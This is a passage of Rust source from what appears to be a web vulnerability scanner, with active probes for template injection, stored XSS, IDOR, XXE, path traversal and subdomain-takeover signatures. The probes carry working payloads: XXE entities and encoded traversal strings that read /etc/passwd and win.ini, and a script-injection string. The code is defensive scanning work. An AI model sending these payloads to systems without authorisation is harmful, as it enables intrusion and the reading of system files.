            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            if body.contains(probe_result) {
                let idx = body.find(probe_result).unwrap_or(0);
                let start = idx.saturating_sub(50);
                let end = (idx + 70).min(body.len());
                findings.push(finding(
                    rule,
                    &probe_url,
                    Some(probe_key.clone()),
                    "active probe",
                    format!(
                        "SSTI: payload '{payload}' evaluated to {probe_result} Ã¢â‚¬â€ \
server-side template injection confirmed: ...{}...",
                        sample(&body[start..end], 180)
                    ),
                ));
                if let Some(f) = findings.last_mut() {
                    f.evidence_request = Some(format!("GET {probe_url}"));
                    f.evidence_response = Some(format!("HTTP {status}\n\n{}", sample(&body, 1000)));
                }
                break 'outer;
            }
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ Stored XSS probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_stored_xss(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let nonce = "sxss7rs";
    let xss_val = format!("{nonce}<script>1</script>");

    // Common field names to inject into
    let fields = [
        "comment",
        "content",
        "text",
        "message",
        "body",
        "review",
        "feedback",
        "note",
        "title",
        "description",
        "name",
        "subject",
        "post",
        "reply",
        "data",
    ];

    // Build submission targets: discovered form actions + known paths
    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for url in form_actions {
        if seen.insert(url.to_string()) {
            targets.push(url.clone());
        }
    }
    for path in &[
        "/api/comments",
        "/api/messages",
        "/api/feedback",
        "/api/reviews",
        "/api/posts",
        "/comment",
        "/submit",
        "/api/submit",
        "/contact",
        "/api/note",
        "/api/reply",
        "/guest-book",
        "/api/guest",
    ] {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }

    // Pages to re-check after submission (where stored content might surface)
    let check_pages: Vec<Url> = std::iter::once(base_url.clone())
        .chain(crawled_urls.iter().take(8).cloned())
        .collect();

    'targets: for target in &targets {
        for field in &fields {
            // Submit the XSS payload
            let form_data = vec![(*field, xss_val.as_str())];
            let Ok(resp) = client.post(target.clone()).form(&form_data).send().await else {
                continue;
            };

            // Check POST response itself + redirect destination
            let final_url = resp.url().clone();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let post_body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);

            let raw_lt = format!("{nonce}<");
            let safe_lt = format!("{nonce}&lt;");

            if post_body.contains(raw_lt.as_str()) && !post_body.contains(safe_lt.as_str()) {
                findings.push(finding(
                    rule,
                    target,
                    Some(format!("field={field}")),
                    "active probe",
                    format!(
                        "Stored XSS: payload via '{field}' reflected unescaped in POST response"
                    ),
                ));
                break 'targets;
            }

            // If redirect happened, check the redirect destination
            if final_url != *target {
                let Ok(rr) = client.get(final_url.clone()).send().await else {
                    continue;
                };
                let Ok(rb) = rr.bytes().await else { continue };
                let redirect_body = String::from_utf8_lossy(&rb[..rb.len().min(max_body_bytes)]);
                if redirect_body.contains(raw_lt.as_str())
                    && !redirect_body.contains(safe_lt.as_str())
                {
                    findings.push(finding(
                        rule, &final_url, Some(format!("field={field} submitted to {target}")), "active probe",
                        format!("Stored XSS: payload via '{field}' appeared unescaped on redirect destination"),
                    ));
                    break 'targets;
                }
            }

            // Check known display pages for the stored payload
            for page_url in &check_pages {
                let Ok(pr) = client.get(page_url.clone()).send().await else {
                    continue;
                };
                let Ok(pb) = pr.bytes().await else { continue };
                let page_body = String::from_utf8_lossy(&pb[..pb.len().min(max_body_bytes)]);
                if page_body.contains(raw_lt.as_str()) && !page_body.contains(safe_lt.as_str()) {
                    findings.push(finding(
                        rule,
                        page_url,
                        Some(format!("field={field} submitted to {target}")),
                        "active probe",
                        format!(
                            "Stored XSS: payload via '{field}' appeared unescaped on {page_url}"
                        ),
                    ));
                    break 'targets;
                }
            }

            break; // only try first successful field name per endpoint
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ Subdomain takeover (passive) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

fn check_subdomain_takeover_passive(
    page: &PageSnapshot,
    rule: &Rule,
    findings: &mut Vec<ScanFinding>,
) {
    let body_lower = page.body.to_lowercase();

    let sigs: &[(&str, &str)] = &[
        (
            "there isn't a github pages site here",
            "GitHub Pages Ã¢â‚¬â€ unclaimed repository",
        ),
        ("no such app", "Heroku Ã¢â‚¬â€ unclaimed app"),
        ("no such app.", "Heroku Ã¢â‚¬â€ unclaimed app"),
        ("nosuchbucket", "AWS S3 Ã¢â‚¬â€ unclaimed bucket"),
        (
            "the specified bucket does not exist",
            "AWS S3 Ã¢â‚¬â€ unclaimed bucket",
        ),
        (
            "repository not found",
            "Bitbucket Pages Ã¢â‚¬â€ unclaimed repository",
        ),
        ("not found - request id:", "Netlify Ã¢â‚¬â€ unclaimed site"),
        (
            "fastly error: unknown domain",
            "Fastly Ã¢â‚¬â€ unclaimed CDN origin",
        ),
        (
            "sorry, this shop is currently unavailable",
            "Shopify Ã¢â‚¬â€ unclaimed store",
        ),
        (
            "this uservoice subdomain is currently available",
            "UserVoice Ã¢â‚¬â€ unclaimed instance",
        ),
        (
            "this domain is not configured",
            "Zendesk Ã¢â‚¬â€ unclaimed help center",
        ),
        ("help center closed", "Zendesk Ã¢â‚¬â€ help center closed"),
        ("project not found", "Surge.sh Ã¢â‚¬â€ unclaimed project"),
        (
            "page not found - squarespace",
            "Squarespace Ã¢â‚¬â€ unclaimed site",
        ),
        (
            "404 web site not found",
            "Azure App Service Ã¢â‚¬â€ unclaimed site",
        ),
        (
            "web app you have attempted to reach is not available",
            "Azure Ã¢â‚¬â€ unclaimed web app",
        ),
        (
            "the request could not be satisfied",
            "AWS CloudFront Ã¢â‚¬â€ origin misconfigured",
        ),
        ("doesn't exist", "Ghost Ã¢â‚¬â€ unclaimed blog"),
        ("unrecognized domain", "Unbounce Ã¢â‚¬â€ unclaimed page"),
    ];

    let requires_corroboration: &[(&str, &str)] = &[
        ("doesn't exist", "ghost"),
        ("unrecognized domain", "unbounce"),
    ];

    const MAX_TAKEOVER_PAGE_BYTES: usize = 6000;
    if page.body.len() > MAX_TAKEOVER_PAGE_BYTES {
        return;
    }

    for (sig, service) in sigs {
        let corroborated = requires_corroboration
            .iter()
            .find(|(s, _)| s == sig)
            .map(|(_, corroborator)| body_lower.contains(corroborator))
            .unwrap_or(true);
        if body_lower.contains(sig) && corroborated {
            findings.push(finding(
                rule,
                &page.url,
                Some(service.to_string()),
                "passive",
                format!(
                    "Subdomain takeover possible: {service}. \
Page contains '{}' Ã¢â‚¬â€ this domain may be claimable on the hosting provider.",
                    sig
                ),
            ));
            return; // one finding per page
        }
    }
}

// Ã¢â€â‚¬Ã¢â€â‚¬ IDOR probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_idor(
    client: &Client,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
    has_auth_context: bool,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();
    // Without an authenticated session, a "different object at id+1/-1" response
    // is just as consistent with ordinary public sequential-ID content (blog
    // posts, product pages) as with a real authorization bypass, so downgrade
    // confidence and say so explicitly rather than reporting it as confirmed.
    let idor_confidence = if has_auth_context { None } else { Some("low") };
    let auth_caveat = if has_auth_context {
        ""
    } else {
        " (no authenticated session was used for this scan, so this may simply be public sequential-ID content rather than an authorization bypass — verify manually)"
    };

    // Param names that are likely to be object identifiers
    let id_params = [
        "id",
        "user_id",
        "account_id",
        "customer_id",
        "order_id",
        "product_id",
        "item_id",
        "post_id",
        "doc_id",
        "record_id",
        "uid",
        "pid",
        "oid",
        "aid",
        "userid",
        "fileid",
        "message_id",
    ];

    // Cap total probes to avoid scan bloat
    let mut probes_done = 0usize;
    const MAX_PROBES: usize = 30;

    'urls: for url in crawled_urls {
        if probes_done >= MAX_PROBES {
            break;
        }

        // Ã¢â€â‚¬Ã¢â€â‚¬ Path-segment IDOR (/users/123, /orders/456/items) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        let path = url.path().to_string();
        let segs: Vec<&str> = path.split('/').filter(|s| !s.is_empty()).collect();

        'segs: for (seg_idx, seg) in segs.iter().enumerate() {
            let Ok(orig_id) = seg.parse::<u64>() else {
                continue;
            };
            // Skip 0 and suspiciously large numbers (timestamps / hashes in decimal)
            if orig_id == 0 || orig_id > 10_000_000 {
                continue;
            }

            // Fetch original response first
            let Ok(orig_resp) = client.get(url.clone()).send().await else {
                continue;
            };
            if orig_resp.status().as_u16() != 200 {
                break 'segs; // if original is not 200, skip this URL
            }
            let Ok(orig_bytes) = orig_resp.bytes().await else {
                continue;
            };
            let orig_body =
                String::from_utf8_lossy(&orig_bytes[..orig_bytes.len().min(max_body_bytes)])
                    .to_string();
            if orig_body.len() < 100 {
                break 'segs; // too small to be meaningful data
            }

            for candidate_id in [orig_id + 1, orig_id.saturating_sub(1)] {
                if candidate_id == 0 || probes_done >= MAX_PROBES {
                    continue;
                }
                probes_done += 1;

                let new_path = segs
                    .iter()
                    .enumerate()
                    .map(|(i, s)| {
                        if i == seg_idx {
                            candidate_id.to_string()
                        } else {
                            (*s).to_string()
                        }
                    })
                    .collect::<Vec<_>>()
                    .join("/");
                let mut probe_url = url.clone();
                probe_url.set_path(&format!("/{new_path}"));

                let Ok(resp) = client.get(probe_url.clone()).send().await else {
                    continue;
                };
                if resp.status().as_u16() != 200 {
                    continue; // 403/404 = access control working
                }
                let Ok(bytes) = resp.bytes().await else {
                    continue;
                };
                let probe_body =
                    String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();

                if body_differs_meaningfully(&orig_body, &probe_body) {
                    let mut idor_finding = finding(
                        rule,
                        &probe_url,
                        Some(format!("path ID {orig_id} -> {candidate_id}")),
                        "active probe",
                        format!(
                            "IDOR: /{} returned 200 with distinct content (orig {}B, probe {}B) - different object may be accessible without authorization{}",
                            new_path,
                            orig_body.len(),
                            probe_body.len(),
                            auth_caveat
                        ),
                    );
                    if let Some(conf) = idor_confidence {
                        idor_finding.confidence = conf.to_string();
                    }
                    idor_finding.evidence_request = Some(format!(
                        "Original: GET /{}\nProbe: GET {probe_url}",
                        segs.join("/")
                    ));
                    idor_finding.evidence_response = Some(format!(
                        "Original -> 200, {}B\nProbe -> 200, {}B\n\n{}",
                        orig_body.len(),
                        probe_body.len(),
                        sample(&probe_body, 2000)
                    ));
                    findings.push(idor_finding);
                    break 'urls;
                }
            }

            break 'segs; // test only the first numeric segment per URL
        }

        if probes_done >= MAX_PROBES || !findings.is_empty() {
            break;
        }

        // Ã¢â€â‚¬Ã¢â€â‚¬ Query-param IDOR (?id=123, ?order_id=456) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();

        'params: for (key, val) in &pairs {
            let k_lower = key.to_lowercase();
            if !id_params
                .iter()
                .any(|p| k_lower == *p || k_lower.ends_with(&format!("_{p}")))
            {
                continue;
            }
            let Ok(orig_id) = val.parse::<u64>() else {
                continue;
            };
            if orig_id == 0 || orig_id > 10_000_000 {
                continue;
            }

            let Ok(orig_resp) = client.get(url.clone()).send().await else {
                continue;
            };
            if orig_resp.status().as_u16() != 200 {
                break 'params;
            }
            let Ok(orig_bytes) = orig_resp.bytes().await else {
                continue;
            };
            let orig_body =
                String::from_utf8_lossy(&orig_bytes[..orig_bytes.len().min(max_body_bytes)])
                    .to_string();
            if orig_body.len() < 100 {
                break 'params;
            }

            for candidate_id in [orig_id + 1, orig_id.saturating_sub(1)] {
                if candidate_id == 0 || probes_done >= MAX_PROBES {
                    continue;
                }
                probes_done += 1;

                let candidate_str = candidate_id.to_string();
                let probe_url = build_probe_url(url, &pairs, key, &candidate_str);

                let Ok(resp) = client.get(probe_url.clone()).send().await else {
                    continue;
                };
                if resp.status().as_u16() != 200 {
                    continue;
                }
                let Ok(bytes) = resp.bytes().await else {
                    continue;
                };
                let probe_body =
                    String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();

                if body_differs_meaningfully(&orig_body, &probe_body) {
                    let mut idor_finding = finding(
                        rule,
                        &probe_url,
                        Some(format!("{key}={val} -> {key}={candidate_id}")),
                        "active probe",
                        format!(
                            "IDOR: {key}={candidate_id} returned 200 with distinct content (orig {}B, probe {}B) - different object accessible without authorization{}",
                            orig_body.len(),
                            probe_body.len(),
                            auth_caveat
                        ),
                    );
                    if let Some(conf) = idor_confidence {
                        idor_finding.confidence = conf.to_string();
                    }
                    idor_finding.evidence_request =
                        Some(format!("Original: GET {url}\nProbe: GET {probe_url}"));
                    idor_finding.evidence_response = Some(format!(
                        "Original -> 200, {}B\nProbe -> 200, {}B\n\n{}",
                        orig_body.len(),
                        probe_body.len(),
                        sample(&probe_body, 2000)
                    ));
                    findings.push(idor_finding);
                    break 'urls;
                }
            }

            break 'params; // test only first matching param per URL
        }
    }

    findings
}

/// Returns true when two response bodies look like genuinely different resources
/// (not the same error/fallback page with trivially different content).
fn body_differs_meaningfully(a: &str, b: &str) -> bool {
    if a == b || b.len() < 100 {
        return false;
    }
    let la = a.len();
    let lb = b.len();
    let larger = la.max(lb);
    let diff = la.abs_diff(lb);
    // Substantial size difference (>8%) OR same size but different first 512 chars
    if diff * 100 / larger > 8 {
        return true;
    }
    // Same-size responses: compare first 512 chars to catch JSON with different field values
    let snippet_a = &a[..a.len().min(512)];
    let snippet_b = &b[..b.len().min(512)];
    snippet_a != snippet_b
}

// Ã¢â€â‚¬Ã¢â€â‚¬ XXE probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_xxe(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Generic XXE payloads Ã¢â‚¬â€ Unix, Windows, SOAP-wrapped
    let unix_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]><r>&f;</r>";
    let win_payload   = "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///c:/windows/win.ini\">]><r>&f;</r>";
    let soap_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]>\
<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\">\
<soapenv:Body><r>&f;</r></soapenv:Body></soapenv:Envelope>";

    let unix_sigs: &[&str] = &[
        "root:x:0:0:",
        "/bin/bash",
        "/bin/sh",
        "nobody:x:",
        "daemon:x:",
    ];
    let win_sigs: &[&str] = &["[fonts]", "[extensions]", "for 16-bit app support"];
    // Error signatures that prove the parser IS processing external entities (blind XXE signal)
    let dtd_error_sigs: &[&str] = &[
        "external entity",
        "dtd not allowed",
        "DOCTYPE is disallowed",
        "access to external",
        "external subset",
        "entity was declared",
        "xerces",
        "xml parse error",
        "xmlexception",
    ];

    // Known XML/SOAP/REST endpoint paths
    let xml_paths = [
        "/api",
        "/api/v1",
        "/api/v2",
        "/api/v3",
        "/soap",
        "/ws",
        "/wsdl",
        "/service",
        "/services",
        "/xml",
        "/rpc",
        "/data",
        "/upload",
        "/import",
        "/parse",
        "/convert",
        "/process",
    ];

    // Build target list: known paths + crawled URLs that look like API endpoints
    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for path in &xml_paths {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }

    for url in crawled_urls {
        let path = url.path().to_lowercase();
        if (path.contains("/api")
            || path.contains("/soap")
            || path.contains("/ws/")
            || path.contains("/rpc")
            || path.contains("/xml")
            || path.contains("/rest")
            || path.contains("/service"))
            && seen.insert(url.to_string())
        {
            targets.push(url.clone());
        }
    }

    // (payload_body, content_type)
    let probes: &[(&str, &str)] = &[
        (unix_payload, "application/xml"),
        (unix_payload, "text/xml"),
        (win_payload, "application/xml"),
        (soap_payload, "application/soap+xml"),
    ];

    'outer: for target in &targets {
        for (payload, content_type) in probes {
            let Ok(resp) = client
                .post(target.clone())
                .header("Content-Type", *content_type)
                .body(*payload)
                .send()
                .await
            else {
                continue;
            };

            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            let body_lower = body.to_lowercase();

            // High confidence: file content visible in response
            for sig in unix_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///etc/passwd".into()),
                        "active probe",
                        format!(
                            "XXE confirmed: /etc/passwd content leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    break 'outer;
                }
            }
            for sig in win_sigs {
                if body_lower.contains(sig) {
                    let idx = body_lower.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///c:/windows/win.ini".into()),
                        "active probe",
                        format!(
                            "XXE confirmed (Windows): win.ini leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    break 'outer;
                }
            }

            // Medium confidence: parser error proves entity processing is enabled
            for sig in dtd_error_sigs {
                if body_lower.contains(sig) {
                    findings.push(finding(
                        rule, target, Some("DTD processing detected".into()), "active probe",
                        format!(
                            "XXE (error-based): XML parser processes external entities Ã¢â‚¬â€ '{sig}' in response. \
Blind XXE via out-of-band channel likely exploitable."
                        ),
                    ));
                    break 'outer;
                }
            }
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ Path Traversal / LFI Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_path_traversal(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // (payload, "unix"|"win"|"php"|"any")
    let payloads: &[(&str, &str)] = &[
        // Ã¢â€â‚¬Ã¢â€â‚¬ Unix basic Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("../etc/passwd", "unix"),
        ("../../etc/passwd", "unix"),
        ("../../../etc/passwd", "unix"),
        ("../../../../etc/passwd", "unix"),
        ("../../../../../etc/passwd", "unix"),
        ("/etc/passwd", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Single URL-encoding (%2F) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%2F..%2F..%2F..%2Fetc%2Fpasswd", "unix"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "unix"),
        ("%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Double URL-encoding (%252F) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%252F..%252F..%252F..%252Fetc%252Fpasswd", "unix"),
        (
            "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "unix",
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Overlong / Unicode slash bypasses Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
